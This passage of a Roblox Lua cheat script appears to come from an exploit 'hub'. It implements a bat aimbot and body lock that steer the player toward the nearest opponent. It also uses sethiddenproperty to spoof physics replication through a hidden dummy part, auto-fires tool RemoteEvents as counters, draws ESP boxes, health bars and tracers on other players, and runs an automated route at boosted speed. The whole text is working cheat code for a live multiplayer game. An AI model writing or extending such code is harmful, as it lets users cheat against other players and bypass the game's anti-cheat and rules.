		local speed=math.max(tonumber(State.autoBatSpeed) or 58,1); if toTarget.Magnitude>1 then root.AssemblyLinearVelocity=toTarget.Unit*speed else root.AssemblyLinearVelocity=Vector3.new(0,root.AssemblyLinearVelocity.Y*0.5,0) end
	end)
end
	startBatAimbot = function()
		local mode=State.aimbotMode or "Normal"
		if mode=="Circle" then circleStart(); return end
		if State.autoPlayEnabled then State.autoPlayEnabled=false; if setAutoPlay then setAutoPlay(false) end; if mobBtnRefs.autoPlay then mobBtnRefs.autoPlay(false) end; stopAutoPlay() end
		if State.desyncBatToggled then State.desyncBatToggled=false; if setDesyncBat then setDesyncBat(false) end; if mobBtnRefs.batDesync then mobBtnRefs.batDesync(false) end; setDesyncBatEnabled(false) end
		if Conns.desyncBatV2 then stopDesyncBatV2() end
		if State.autoTPEnabled then stopAutoTP() end
		State.autoBatToggled=true
		if mode=="Bypass" then startPredictedAimbot() else startSourceBypassAimbot() end
		if setAutoBat then setAutoBat(true) end
	end
	stopBatAimbot = function()
		stopSourceBypassAimbot(); stopPredictedAimbot()
		circleStop()
	end
	LP.CharacterAdded:Connect(function()
		if State.autoBatToggled and State.aimbotMode~="Circle" then
			task.wait(0.5)
			stopSourceBypassAimbot(); stopPredictedAimbot()
			if State.aimbotMode=="Bypass" then startPredictedAimbot() else startSourceBypassAimbot() end
		end
	end)
	end

	task.spawn(function()
		while true do
			pcall(function()
				local ok,val=pcall(function() return LP.Ping end)
				if ok and type(val)=="number" and val>0 then CircleState.realPingMs=val; return end
				local ok2,val2=pcall(function() return game:GetService("Stats").Network.ServerStatsItem["Data Ping"]:GetValue() end)
				if ok2 and type(val2)=="number" then CircleState.realPingMs=math.floor(val2); return end
			end)
			task.wait(0.5)
		end
	end)

	local function updatePing()
		local pingSeconds=CircleState.realPingMs/1000
		table.insert(CircleState.pingHistory,pingSeconds)
		if #CircleState.pingHistory>CircleCFG.PING_SAMPLE_SIZE then table.remove(CircleState.pingHistory,1) end
		local sum=0; for _,p in ipairs(CircleState.pingHistory) do sum=sum+p end
		CircleState.currentPing=sum/#CircleState.pingHistory
		CircleState.currentPing=math.clamp(CircleState.currentPing,CircleCFG.MIN_PING_COMPENSATION,CircleCFG.MAX_PING_COMPENSATION)
	end
	task.spawn(function() while true do wait(0.5); pcall(updatePing) end end)

	LP.CharacterAdded:Connect(function(char)
		if State.autoBatToggled then
			task.wait(0.5)
			startFollowing(char)
		end
	end)
end
-- ============================================================

local function getClosestTarget()
	local root = LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
	if not root then return nil end
	local closest, minDist = nil, math.huge
	for _, plr in ipairs(Players:GetPlayers()) do
		if plr ~= LP and plr.Character then
			local tRoot = plr.Character:FindFirstChild("HumanoidRootPart")
			local hum = plr.Character:FindFirstChildOfClass("Humanoid")
			if tRoot and hum and hum.Health > 0 then
				local dist = (tRoot.Position - root.Position).Magnitude
				if dist < minDist then
					minDist = dist
					closest = tRoot
				end
			end
		end
	end
	return closest
end

local function bodyLockTick()
	local char = LP.Character; if not char then return end
	local root = char:FindFirstChild("HumanoidRootPart"); if not root then return end
	local hum = char:FindFirstChildOfClass("Humanoid"); if not hum then return end
	local target = getClosestTarget()
	if not target then
		if not hum.AutoRotate then hum.AutoRotate = true end
		return
	end
	local dist = (target.Position - root.Position).Magnitude
	if dist > State.bodyLockRange then
		if not hum.AutoRotate then hum.AutoRotate = true end
		return
	end
	if hum.AutoRotate then hum.AutoRotate = false end
	local targetVel = target.AssemblyLinearVelocity
	local predictTime = math.clamp(targetVel.Magnitude / 150, 0.05, 0.2)
	local predictedPos = target.Position + targetVel * predictTime
	local flatTarget = Vector3.new(predictedPos.X, root.Position.Y, predictedPos.Z)
	local toPredict = flatTarget - root.Position
	if toPredict.Magnitude > 0.1 then
		local goalCF = CFrame.lookAt(root.Position, flatTarget)
		local diffCF = root.CFrame:Inverse() * goalCF
		local _, ry, _ = diffCF:ToEulerAnglesXYZ()
		ry = math.clamp(ry, -2.5, 2.5)
		root.AssemblyAngularVelocity = root.CFrame:VectorToWorldSpace(Vector3.new(0, ry * 42, 0))
	end
end

startBodyLock=function()
	if Conns.bodyLock then Conns.bodyLock:Disconnect() end
	Conns.bodyLock = RunService.RenderStepped:Connect(function()
		if State.bodyLockEnabled then bodyLockTick() end
	end)
end

stopBodyLock=function()
	if Conns.bodyLock then Conns.bodyLock:Disconnect(); Conns.bodyLock = nil end
	local char = LP.Character
	local root = char and char:FindFirstChild("HumanoidRootPart")
	if root then root.AssemblyAngularVelocity = Vector3.zero end
	local hum = char and char:FindFirstChildOfClass("Humanoid")
	if hum then hum.AutoRotate = true end
end

local function ensureAntiDesyncDummy()
	if antiDesyncDummy and antiDesyncDummy.Parent then return antiDesyncDummy end
	local old = workspace:FindFirstChild("RyukAntiTpBatRoot")
	if old then old:Destroy() end
	antiDesyncDummy = Instance.new("Part")
	antiDesyncDummy.Name = "RyukAntiTpBatRoot"
	antiDesyncDummy.Size = Vector3.new(2, 2, 1)
	antiDesyncDummy.Anchored = true
	antiDesyncDummy.CanCollide = false
	antiDesyncDummy.CanQuery = false
	antiDesyncDummy.CanTouch = false
	antiDesyncDummy.Transparency = 1
	antiDesyncDummy.CFrame = CFrame.new(0, -1000, 0)
	antiDesyncDummy.AssemblyLinearVelocity = Vector3.new(0, -1000, 0)
	antiDesyncDummy.Parent = workspace
	return antiDesyncDummy
end

local function setAntiDesyncReplicationRoot(root, target)
	if sethiddenproperty then
		return pcall(function() sethiddenproperty(root, "PhysicsRepRootPart", target) end)
	end
	return pcall(function() root.PhysicsRepRootPart = target end)
end

startAntiDesync=function()
	if Conns.antiDesync then Conns.antiDesync:Disconnect(); Conns.antiDesync = nil end
	if State.desyncBatToggled then
		State.desyncBatToggled = false
		if setDesyncBat then setDesyncBat(false) end
		if mobBtnRefs.batDesync then mobBtnRefs.batDesync(false) end
		stopDesyncBat()
	end
	if Conns.desyncBatV2 then stopDesyncBatV2() end
	State.antiDesyncToggled = true
	ensureAntiDesyncDummy()
	Conns.antiDesync = RunService.Stepped:Connect(function()
		if not State.antiDesyncToggled then return end
		local char = LP.Character; if not char then return end
		local root = char:FindFirstChild("HumanoidRootPart"); if not root then return end
		local dummy = ensureAntiDesyncDummy()
		local rootPosition = root.Position
		dummy.CFrame = CFrame.new(rootPosition.X, -1000, rootPosition.Z)
		dummy.Anchored = true
		dummy.AssemblyLinearVelocity = Vector3.new(0, -1000, 0)
		setAntiDesyncReplicationRoot(root, dummy)
	end)
end

stopAntiDesync=function()
	State.antiDesyncToggled = false
	if Conns.antiDesync then Conns.antiDesync:Disconnect(); Conns.antiDesync = nil end
	local root = LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
	if root then setAntiDesyncReplicationRoot(root, root) end
	if antiDesyncDummy then antiDesyncDummy:Destroy(); antiDesyncDummy = nil end
end

local function findMedusa()
	local char=LP.Character; if not char then return nil end
	for _,tool in ipairs(char:GetChildren()) do
		if tool:IsA("Tool") then local tn=tool.Name:lower()
			if tn:find("medusa") or tn:find("head") or tn:find("stone") then return tool end end
	end
	local bp2=LP:FindFirstChild("Backpack")
	if bp2 then for _,tool in ipairs(bp2:GetChildren()) do
		if tool:IsA("Tool") then local tn=tool.Name:lower()
			if tn:find("medusa") or tn:find("head") or tn:find("stone") then return tool end end
	end end
	return nil
end
local function useMedusaCounter()
	if State.medusaDebounce then return end
	if tick()-State.medusaLastUsed<MEDUSA_COOLDOWN then return end
	local char=LP.Character; if not char then return end
	State.medusaDebounce=true
	local med=findMedusa(); if not med then State.medusaDebounce=false; return end
	if med.Parent~=char then local hum2=char:FindFirstChildOfClass("Humanoid"); if hum2 then hum2:EquipTool(med) end end
	pcall(function() med:Activate() end)
	State.medusaLastUsed=tick(); State.medusaDebounce=false
end
local function onAnchorChanged(part)
	return part:GetPropertyChangedSignal("Anchored"):Connect(function()
		if part.Anchored and part.Transparency==1 then useMedusaCounter() end
	end)
end
setupMedusaCounter=function(char)
	stopMedusaCounter(); if not char then return end
	for _,part in ipairs(char:GetDescendants()) do if part:IsA("BasePart") then table.insert(Conns.anchor,onAnchorChanged(part)) end end
	table.insert(Conns.anchor,char.DescendantAdded:Connect(function(part)
		if part:IsA("BasePart") then table.insert(Conns.anchor,onAnchorChanged(part)) end
	end))
end
stopMedusaCounter=function()
	for _,c in pairs(Conns.anchor) do pcall(function() c:Disconnect() end) end; Conns.anchor={}
end

local BAT_COUNTER_SLAP_LIST={"Bat","Slap","Iron Slap","Gold Slap","Diamond Slap","Emerald Slap","Ruby Slap","Dark Matter Slap","Flame Slap","Nuclear Slap","Galaxy Slap","Glitched Slap"}

local function findBatForCounter()
	local char=LP.Character; if not char then return nil end
	local bp=LP:FindFirstChildOfClass("Backpack")
	for _,name in ipairs(BAT_COUNTER_SLAP_LIST) do
		local t=char:FindFirstChild(name) or (bp and bp:FindFirstChild(name)); if t then return t end
	end
	for _,tool in ipairs(char:GetChildren()) do
		if tool:IsA("Tool") and (tool.Name:lower():find("bat") or tool.Name:lower():find("slap")) then return tool end
	end
	if bp then
		for _,tool in ipairs(bp:GetChildren()) do
			if tool:IsA("Tool") and (tool.Name:lower():find("bat") or tool.Name:lower():find("slap")) then return tool end
		end
	end
	return nil
end

local function swingBatForCounter(bat,char)
	local hum2=char:FindFirstChildOfClass("Humanoid")
	if bat.Parent~=char then if hum2 then pcall(function() hum2:EquipTool(bat) end) end; task.wait(0.05) end
	local remote=bat:FindFirstChildOfClass("RemoteEvent") or bat:FindFirstChildOfClass("RemoteFunction")
	if remote and remote:IsA("RemoteEvent") then
		pcall(function() remote:FireServer() end); task.wait(0.15); pcall(function() remote:FireServer() end)
	else
		pcall(function() bat:Activate() end); task.wait(0.15); pcall(function() bat:Activate() end)
	end
end

startBatCounter=function()
	if Conns.batCounter then return end
	Conns.batCounter=RunService.Heartbeat:Connect(function()
		if not State.batCounterEnabled or State.batCounterDebounce then return end
		local char=LP.Character; if not char then return end
		local hum2=char:FindFirstChildOfClass("Humanoid"); if not hum2 then return end
		local st=hum2:GetState()
		if st==Enum.HumanoidStateType.Physics or st==Enum.HumanoidStateType.Ragdoll or st==Enum.HumanoidStateType.FallingDown then
			State.batCounterDebounce=true
			task.spawn(function()
				local bat=findBatForCounter()
				if bat then swingBatForCounter(bat,char) end
				task.wait(0.5)
				State.batCounterDebounce=false
			end)
		end
	end)
end

stopBatCounter=function()
	if Conns.batCounter then Conns.batCounter:Disconnect(); Conns.batCounter=nil end
	State.batCounterDebounce=false
end

-- ============================================================
-- ESP FUNCTIONS MOVED TO State TO REDUCE REGISTERS
-- ============================================================
local ESP_PINK = Color3.fromRGB(160,160,160)
local ESP_PINK_SOFT = Color3.fromRGB(205,205,205)

State.espObjects = {}

function State:hideEspData(data)
	if type(data)~="table" then return end
	for _,line in pairs(data.Lines or {}) do line.Visible=false end
	if data.HealthBG then data.HealthBG.Visible=false end
	if data.HealthFG then data.HealthFG.Visible=false end
	if data.DistText then data.DistText.Visible=false end
	if data.TracerLine then data.TracerLine.Visible=false end
end

function State:removeEspForPlayer(p)
	local data=State.espObjects[p]
	if not data then return end
	if type(data)=="table" then
		for _,line in pairs(data.Lines or {}) do pcall(function() line:Remove() end) end
		pcall(function() data.HealthBG:Remove() end)
		pcall(function() data.HealthFG:Remove() end)
		pcall(function() data.DistText:Remove() end)
		pcall(function() data.TracerLine:Remove() end)
	end
	State.espObjects[p]=nil
end

function State:createEspForPlayer(p)
	if p==LP or not Drawing then return end
	if State.espObjects[p] and type(State.espObjects[p])=="table" then return end
	local lines={}
	for i=1,4 do
		local line=Drawing.new("Line")
		line.Color=ESP_PINK; line.Thickness=1.5; line.Transparency=1; line.Visible=false
		lines[i]=line
	end
	local healthBG=Drawing.new("Line"); healthBG.Color=Color3.fromRGB(35,20,30); healthBG.Thickness=4; healthBG.Transparency=1; healthBG.Visible=false
	local healthFG=Drawing.new("Line"); healthFG.Color=ESP_PINK_SOFT; healthFG.Thickness=2.5; healthFG.Transparency=1; healthFG.Visible=false
	local distText=Drawing.new("Text"); distText.Color=ESP_PINK_SOFT; distText.Size=11; distText.Center=false; distText.Outline=true; distText.Font=Drawing.Fonts.Plex; distText.Visible=false
	local tracer=Drawing.new("Line"); tracer.Color=ESP_PINK; tracer.Thickness=1.5; tracer.Transparency=1; tracer.Visible=false
	State.espObjects[p]={Lines=lines,HealthBG=healthBG,HealthFG=healthFG,DistText=distText,TracerLine=tracer}
end

function State:ensureEspLoop()
	if Conns.esp then return end
	if not Drawing then return end
	for _,p in ipairs(Players:GetPlayers()) do State:createEspForPlayer(p) end
	Conns.esp=RunService.RenderStepped:Connect(function()
		if not (State.espEnabled or State.tracerEnabled) then
			for _,data in pairs(State.espObjects) do State:hideEspData(data) end
			return
		end
		local cam=workspace.CurrentCamera; if not cam then return end
		local vp=cam.ViewportSize
		for _,p in ipairs(Players:GetPlayers()) do
			if p~=LP and not State.espObjects[p] then State:createEspForPlayer(p) end
		end
		for p,data in pairs(State.espObjects) do
			if not p or not p.Parent or type(data)~="table" then State:removeEspForPlayer(p); continue end
			local char=p.Character
			local root=char and char:FindFirstChild("HumanoidRootPart")
			local head=char and char:FindFirstChild("Head")
			local hum=char and char:FindFirstChildOfClass("Humanoid")
			if not (root and head and hum and hum.Health>0) then State:hideEspData(data); continue end
			local _,onScreen=cam:WorldToViewportPoint(root.Position)
			local topW=Vector3.new(root.Position.X,head.Position.Y+0.5,root.Position.Z)
			local botW=Vector3.new(root.Position.X,root.Position.Y-3,root.Position.Z)
			local top,topOn=cam:WorldToViewportPoint(topW)
			local bot,botOn=cam:WorldToViewportPoint(botW)
			if State.espEnabled and onScreen and (topOn or botOn) then
				local height=math.abs(top.Y-bot.Y)
				local width=height*0.5
				local left=top.X-width/2
				local right=top.X+width/2
				local L=data.Lines
				L[1].From=Vector2.new(left,top.Y); L[1].To=Vector2.new(right,top.Y); L[1].Color=ESP_PINK; L[1].Visible=true
				L[2].From=Vector2.new(left,bot.Y); L[2].To=Vector2.new(right,bot.Y); L[2].Color=ESP_PINK; L[2].Visible=true
				L[3].From=Vector2.new(left,top.Y); L[3].To=Vector2.new(left,bot.Y); L[3].Color=ESP_PINK; L[3].Visible=true
				L[4].From=Vector2.new(right,top.Y); L[4].To=Vector2.new(right,bot.Y); L[4].Color=ESP_PINK; L[4].Visible=true
				local hpPct=math.clamp(hum.Health/math.max(hum.MaxHealth,1),0,1)
				local barX=left-6
				data.HealthBG.From=Vector2.new(barX,top.Y); data.HealthBG.To=Vector2.new(barX,bot.Y); data.HealthBG.Visible=true
				data.HealthFG.From=Vector2.new(barX,bot.Y-(height*hpPct)); data.HealthFG.To=Vector2.new(barX,bot.Y); data.HealthFG.Color=ESP_PINK_SOFT; data.HealthFG.Visible=true
				local dist=math.floor((cam.CFrame.Position-root.Position).Magnitude)
				data.DistText.Position=Vector2.new(right+5,top.Y+(height/2)-6); data.DistText.Text=dist.."m"; data.DistText.Color=ESP_PINK_SOFT; data.DistText.Visible=true
			else
				for _,line in pairs(data.Lines or {}) do line.Visible=false end
				data.HealthBG.Visible=false; data.HealthFG.Visible=false; data.DistText.Visible=false
			end
			if State.tracerEnabled and onScreen then
				local pos=cam:WorldToViewportPoint(root.Position)
				data.TracerLine.From=Vector2.new(vp.X/2,vp.Y)
				data.TracerLine.To=Vector2.new(pos.X,pos.Y)
				data.TracerLine.Color=ESP_PINK
				data.TracerLine.Visible=true
			else
				data.TracerLine.Visible=false
			end
		end
	end)
end

function State:stopEspLoopIfIdle()
	if State.espEnabled or State.tracerEnabled then return end
	if Conns.esp then Conns.esp:Disconnect(); Conns.esp=nil end
	for p in pairs(State.espObjects) do State:removeEspForPlayer(p) end
	State.espObjects={}
end

startEsp=function()
	State.espEnabled=true
	State:ensureEspLoop()
end

stopEsp=function()
	State.espEnabled=false
	for _,data in pairs(State.espObjects) do
		if type(data)=="table" then
			for _,line in pairs(data.Lines or {}) do line.Visible=false end
			if data.HealthBG then data.HealthBG.Visible=false end
			if data.HealthFG then data.HealthFG.Visible=false end
			if data.DistText then data.DistText.Visible=false end
		end
	end
	State:stopEspLoopIfIdle()
end

startTracer=function()
	State.tracerEnabled=true
	State:ensureEspLoop()
end

stopTracer=function()
	State.tracerEnabled=false
	for _,data in pairs(State.espObjects) do if type(data)=="table" and data.TracerLine then data.TracerLine.Visible=false end end
	State:stopEspLoopIfIdle()
end

State.trackConnection(Players.PlayerAdded:Connect(function(p)
	State.trackConnection(p.CharacterAdded:Connect(function()
		task.wait(0.5)
		if not State.instanceToken.alive then return end
		if State.espEnabled or State.tracerEnabled then State:createEspForPlayer(p) end
	end))
end))
State.trackConnection(Players.PlayerRemoving:Connect(function(p) State:removeEspForPlayer(p) end))

-- ============================================================
-- AUTO PLAY (Kawatan Hub logic + floating panel)
-- ============================================================
;(function()
	local AP=State.AutoPlay
	local ContextActionService=game:GetService("ContextActionService")
	local routes={
		START_A={
			StartPoint=Vector3.new(-484.37,-5.22,94.32),
			Route={Vector3.new(-476,-8,29),Vector3.new(-480,-6,25),Vector3.new(-486,-6,25),Vector3.new(-475.75,-7.03,94.03)},
		},
		START_B={
			StartPoint=Vector3.new(-485.08,-5.22,25.94),
			Route={Vector3.new(-476.07,-8,91.05),Vector3.new(-480.07,-6,95.05),Vector3.new(-486.07,-6,95.05),Vector3.new(-476.08,-6.89,25.65)},
		},
	}
	local movementBlocked=false
	local function blockMovement(on)
		ContextActionService:UnbindAction("RyukAutoPlayBlock")
		movementBlocked=false
		if not on then
			local char=LP.Character; local hum=char and char:FindFirstChildOfClass("Humanoid")
			if hum then hum:Move(Vector3.zero,false) end
		end
	end
	local function getMyPlot()
		local plotPositions={[3]=Vector3.new(-476.75,10.46,7.11),[7]=Vector3.new(-476.75,10.46,114.11)}
		for plotNum,position in pairs(plotPositions) do
			for _,obj in ipairs(workspace:GetDescendants()) do
				if obj:IsA("BasePart") and obj.Name=="PlotSign" and (obj.Position-position).Magnitude<5 then
					for _,label in ipairs(obj:GetDescendants()) do
						if label:IsA("TextLabel") and label.Text~="" and (string.find(label.Text,LP.Name,1,true) or string.find(label.Text,LP.DisplayName,1,true)) then return plotNum end
					end
				end
			end
		end
	end
	AP.updateSpawn=function()
		if State.autoPlaySide=="Left" then AP.detectedSpawn=2; return end
		if State.autoPlaySide=="Right" then AP.detectedSpawn=1; return end
		local plot=getMyPlot()
		if plot==3 then AP.detectedSpawn=1; return end
		if plot==7 then AP.detectedSpawn=2; return end
		local char=LP.Character; local root=char and char:FindFirstChild("HumanoidRootPart")
		if root then AP.detectedSpawn=root.Position.Z<60 and 1 or 2 end
	end
	local function baseRoute()
		if not AP.detectedSpawn then AP.updateSpawn() end
		return AP.detectedSpawn==1 and routes.START_B or AP.detectedSpawn==2 and routes.START_A or nil
	end
	local function buildRoute(originalRoute)
		local invertZ=AP.detectedSpawn==1
		local route={Route={}}
		for i=1,4 do
			local original=originalRoute.Route[i]; local offset=AP.offsets["Point"..i]
			local z=invertZ and -offset.z or offset.z
			route.Route[i]=Vector3.new(original.X+offset.x,original.Y,original.Z+z)
		end
		local startOffset=AP.offsets.Point5; local startZ=invertZ and -startOffset.z or startOffset.z
		route.StartPoint=Vector3.new(originalRoute.StartPoint.X+startOffset.x,originalRoute.StartPoint.Y,originalRoute.StartPoint.Z+startZ)
		return route
	end
	local function routePoints()
		local original=baseRoute(); if not original then return {} end
		local route=buildRoute(original); local points={route.StartPoint}
		for _,point in ipairs(route.Route) do table.insert(points,point) end
		return points
	end
	AP.clearWaypointESP=function()
		for _,sphere in ipairs(AP.waypointSpheres) do if sphere and sphere.Parent then sphere:Destroy() end end
		AP.waypointSpheres={}
	end
	AP.updateWaypointESP=function()
		AP.clearWaypointESP()
		if not State.autoPlayWaypointESP then return end
		AP.updateSpawn()
		for i,pos in ipairs(routePoints()) do
			local sphere=Instance.new("Part")
			sphere.Name="RyukAutoPlayWaypoint"; sphere.Shape=Enum.PartType.Ball; sphere.Size=Vector3.new(1.5,1.5,1.5)
			sphere.Color=C.white; sphere.Material=Enum.Material.Neon; sphere.Anchored=true
			sphere.CanCollide=false; sphere.CanTouch=false; sphere.CanQuery=false; sphere.Position=pos; sphere.Parent=workspace
			local hl=Instance.new("Highlight",sphere); hl.FillColor=C.pink; hl.OutlineColor=C.white; hl.FillTransparency=0.5; hl.DepthMode=Enum.HighlightDepthMode.AlwaysOnTop
			local bb=Instance.new("BillboardGui",sphere); bb.Size=UDim2.new(0,100,0,30); bb.StudsOffset=Vector3.new(0,2.5,0); bb.AlwaysOnTop=true
			local label=Instance.new("TextLabel",bb); label.Size=UDim2.fromScale(1,1); label.BackgroundTransparency=1
			label.Text=i==1 and "Start/End" or "Waypoint "..(i-1); label.TextColor3=C.white; label.Font=Enum.Font.GothamBold; label.TextSize=12; label.TextStrokeTransparency=0.2
			table.insert(AP.waypointSpheres,sphere)
		end
	end
	local function clearWalkParts()
		for _,part in ipairs(AP.autoWalkParts) do if part and part.Parent then part:Destroy() end end
		AP.autoWalkParts={}
	end
	local function drawRoute(route)
		clearWalkParts()
		for _,pos in ipairs({route.StartPoint,route.Route[1],route.Route[2],route.Route[3],route.Route[4]}) do
			local part=Instance.new("Part"); part.Name="RyukAutoWalkPoint"; part.Size=Vector3.new(1,1,1)
			part.Anchored=true; part.CanCollide=false; part.CanTouch=false; part.CanQuery=false; part.Transparency=0.65
			part.Material=Enum.Material.Neon; part.Color=C.white; part.Position=pos; part.Parent=workspace
			table.insert(AP.autoWalkParts,part)
		end
	end
	local function fastSpeed()
		return State.burstActive and (tonumber(State.burstNormalSpeed) or State.normalSpeed) or tonumber(State.normalSpeed) or 60
	end
	local function stealSpeed()
		return State.burstActive and (tonumber(State.burstCarrySpeed) or State.carrySpeed) or tonumber(State.carrySpeed) or 30
	end
	-- ==== Auto Play logic + floating panel (ported from Kawatan Hub) ====
	local PANEL={
		bg=Color3.fromRGB(10,10,10), surface=Color3.fromRGB(45,45,45), accent=Color3.fromRGB(95,95,95),
		line=Color3.fromRGB(175,175,175), text=Color3.fromRGB(235,235,235), dim=Color3.fromRGB(150,150,150),
	}
	local panelGui,statusLabel,startBtn,modeBtns
	local function setStatus()
		if statusLabel then statusLabel.Text=(AP.routeRunning and "Running" or "Idle").." | "..tostring(State.autoPlayMode) end
		if startBtn then
			startBtn.Text=AP.routeRunning and "STOP" or "PLAY"
			startBtn.BackgroundColor3=AP.routeRunning and PANEL.accent or PANEL.surface
		end
		if modeBtns then
			for name,b in pairs(modeBtns) do
				local on=State.autoPlayMode==name
				b.BackgroundColor3=on and PANEL.accent or PANEL.surface
				b.TextColor3=on and PANEL.text or PANEL.dim
			end
		end
		if AP.modeBtn then AP.modeBtn.Text="Mode: "..State.autoPlayMode end
	end
	local function moveToPoint(point,speedFn,routeId)
		local char=LP.Character; local root=char and char:FindFirstChild("HumanoidRootPart")
		if not root then return false end
		while AP.routeRunning and routeId==AP.currentRouteId do
			if not root.Parent then return false end
			local direction=Vector3.new(point.X-root.Position.X,0,point.Z-root.Position.Z)
			if direction.Magnitude<2 then break end
			direction=direction.Unit
			local spd=speedFn()
			root.AssemblyLinearVelocity=Vector3.new(direction.X*spd,root.AssemblyLinearVelocity.Y,direction.Z*spd)
			task.wait()
		end
		if root.Parent then root.AssemblyLinearVelocity=Vector3.new(0,root.AssemblyLinearVelocity.Y,0) end
		return AP.routeRunning and routeId==AP.currentRouteId
	end
	local function finishRoute(routeId)
		if routeId and routeId~=AP.currentRouteId then return end
		AP.routeRunning=false; clearWalkParts(); blockMovement(false)
		local char=LP.Character; local hum=char and char:FindFirstChildOfClass("Humanoid")
		if hum then hum:Move(Vector3.zero,false) end
		setStatus()
		if State.autoPlayAutoToggle and State.autoPlayEnabled then
			State.autoPlayEnabled=false
			if setAutoPlay then setAutoPlay(false) end
			if mobBtnRefs.autoPlay then mobBtnRefs.autoPlay(false) end
			if AP.stop then AP.stop() end
		end
	end
	local function walkRoute(route,routeId)
		if not moveToPoint(route.Route[1],fastSpeed,routeId) then return finishRoute(routeId) end
		if not moveToPoint(route.Route[2],fastSpeed,routeId) then return finishRoute(routeId) end
		if not moveToPoint(route.Route[3],fastSpeed,routeId) then return finishRoute(routeId) end
		if State.autoPlayMode=="Semi" then return finishRoute(routeId) end
		local leaveDelay=tonumber(AP.cooldown) or 0.1
		if leaveDelay>0 then task.wait(leaveDelay) end
		if not AP.routeRunning or routeId~=AP.currentRouteId then return finishRoute(routeId) end
		if not moveToPoint(route.Route[2],stealSpeed,routeId) then return finishRoute(routeId) end
		if State.autoPlayMode=="Half" then return finishRoute(routeId) end
		if not moveToPoint(route.Route[1],stealSpeed,routeId) then return finishRoute(routeId) end
		if not moveToPoint(route.Route[4],stealSpeed,routeId) then return finishRoute(routeId) end
		if not moveToPoint(route.StartPoint,stealSpeed,routeId) then return finishRoute(routeId) end
		finishRoute(routeId)
	end
	AP.capture=function(pointName)
		AP.updateSpawn(); local original=baseRoute(); if not original then return false end
		local char=LP.Character; local root=char and char:FindFirstChild("HumanoidRootPart"); if not root then return false end
		local point
		if pointName=="Point5" then point=original.StartPoint else point=original.Route[tonumber(string.sub(pointName,6))] end
		if not point then return false end
		local dz=root.Position.Z-point.Z; if AP.detectedSpawn==1 then dz=-dz end
		AP.offsets[pointName]={x=root.Position.X-point.X,z=dz}
		return true
	end
	local function stopRoute()
		AP.currentRouteId+=1; AP.routeRunning=false; clearWalkParts(); blockMovement(false)
		local char=LP.Character; local root=char and char:FindFirstChild("HumanoidRootPart")
		if root then root.AssemblyLinearVelocity=Vector3.new(0,root.AssemblyLinearVelocity.Y,0) end
		setStatus()
	end
	local function startRoute()
		stopRoute()
		if State.autoBatToggled then State.autoBatToggled=false; if setAutoBat then setAutoBat(false) end; if mobBtnRefs.autoBat then mobBtnRefs.autoBat(false) end; stopBatAimbot() end
		AP.updateSpawn(); local original=baseRoute(); if not original then return end
		if State.autoPlayWaypointESP then AP.updateWaypointESP() end
		AP.currentRouteId+=1; local routeId=AP.currentRouteId; AP.routeRunning=true
		local route=buildRoute(original); drawRoute(route); setStatus()
		task.spawn(function()
			local ok=pcall(walkRoute,route,routeId)
			if not ok then finishRoute(routeId) end
		end)
	end
	local function mkPanelBtn(parent,text,size,pos)
		local b=Instance.new("TextButton")
		b.Size=size; b.Position=pos; b.BackgroundColor3=PANEL.surface; b.BorderSizePixel=0
		b.TextColor3=PANEL.text; b.Font=Enum.Font.GothamBold; b.TextSize=11; b.Text=text; b.AutoButtonColor=false
		b.Parent=parent; Instance.new("UICorner",b).CornerRadius=UDim.new(0,4)
		return b
	end
	local function destroyPanel()
		if panelGui then panelGui:Destroy() end
		panelGui,statusLabel,startBtn,modeBtns=nil,nil,nil,nil
	end
	local function createPanel()
		if panelGui or not State.autoPlayEnabled then return end
		local pg=LP:WaitForChild("PlayerGui")
		local old=pg:FindFirstChild("RyukAutoPlayPanel"); if old then old:Destroy() end
		local gui=Instance.new("ScreenGui"); gui.Name="RyukAutoPlayPanel"; gui.ResetOnSpawn=false
		gui.DisplayOrder=999997; gui.ZIndexBehavior=Enum.ZIndexBehavior.Global; gui.Parent=pg
		panelGui=gui
		local frame=Instance.new("Frame")
		frame.Size=UDim2.new(0,200,0,92)
		frame.Position=AP.panelPos or UDim2.new(0.5,90,0.5,-46)
		frame.BackgroundColor3=PANEL.bg; frame.BackgroundTransparency=0.05; frame.BorderSizePixel=0
		frame.Active=true; frame.Draggable=true; frame.Parent=gui
		Instance.new("UICorner",frame).CornerRadius=UDim.new(0,8)
		local stroke=Instance.new("UIStroke"); stroke.Color=PANEL.line; stroke.Thickness=1.5; stroke.Transparency=0.3; stroke.Parent=frame
		frame:GetPropertyChangedSignal("Position"):Connect(function() AP.panelPos=frame.Position end)
		local title=Instance.new("TextLabel")
		title.Size=UDim2.new(0,100,0,22); title.Position=UDim2.new(0,8,0,2); title.BackgroundTransparency=1
		title.Text="Auto Play"; title.TextColor3=PANEL.line; title.Font=Enum.Font.GothamBold; title.TextSize=13
		title.TextXAlignment=Enum.TextXAlignment.Left; title.Parent=frame
		statusLabel=Instance.new("TextLabel")
		statusLabel.Size=UDim2.new(1,-16,0,22); statusLabel.Position=UDim2.new(0,8,0,2); statusLabel.BackgroundTransparency=1
		statusLabel.TextColor3=PANEL.dim; statusLabel.Font=Enum.Font.Gotham; statusLabel.TextSize=9
		statusLabel.TextXAlignment=Enum.TextXAlignment.Right; statusLabel.Parent=frame
		startBtn=mkPanelBtn(frame,"PLAY",UDim2.new(1,-14,0,30),UDim2.new(0,7,0,26))
		startBtn.TextSize=13
		startBtn.MouseButton1Click:Connect(function() if AP.routeRunning then stopRoute() else startRoute() end end)
		local half=mkPanelBtn(frame,"HALF",UDim2.new(0.5,-9,0,22),UDim2.new(0,7,0,62))
		local full=mkPanelBtn(frame,"FULL",UDim2.new(0.5,-9,0,22),UDim2.new(0.5,2,0,62))
		modeBtns={Half=half,Full=full}
		half.MouseButton1Click:Connect(function() State.autoPlayMode="Half"; setStatus() end)
		full.MouseButton1Click:Connect(function() State.autoPlayMode="Full"; setStatus() end)
		setStatus()
	end
	State.trackConnection(LP.CharacterAdded:Connect(function() if AP.routeRunning then stopRoute() end end))
	AP.stop=function()
		stopRoute(); AP.clearWaypointESP(); destroyPanel()
	end
	AP.start=function()
		State.autoPlayEnabled=true
		createPanel()
		if State.autoPlayWaypointESP then AP.updateWaypointESP() end
		task.spawn(function()
			while State.autoPlayEnabled do
				task.wait(2); AP.updateSpawn()
				if State.autoPlayWaypointESP then AP.updateWaypointESP() end
			end
		end)
	end
	AP.toggleRoute=function()
		if not panelGui then return end
		if AP.routeRunning then stopRoute() else startRoute() end
	end
end)()

startAutoPlay=function() State.AutoPlay.start() end
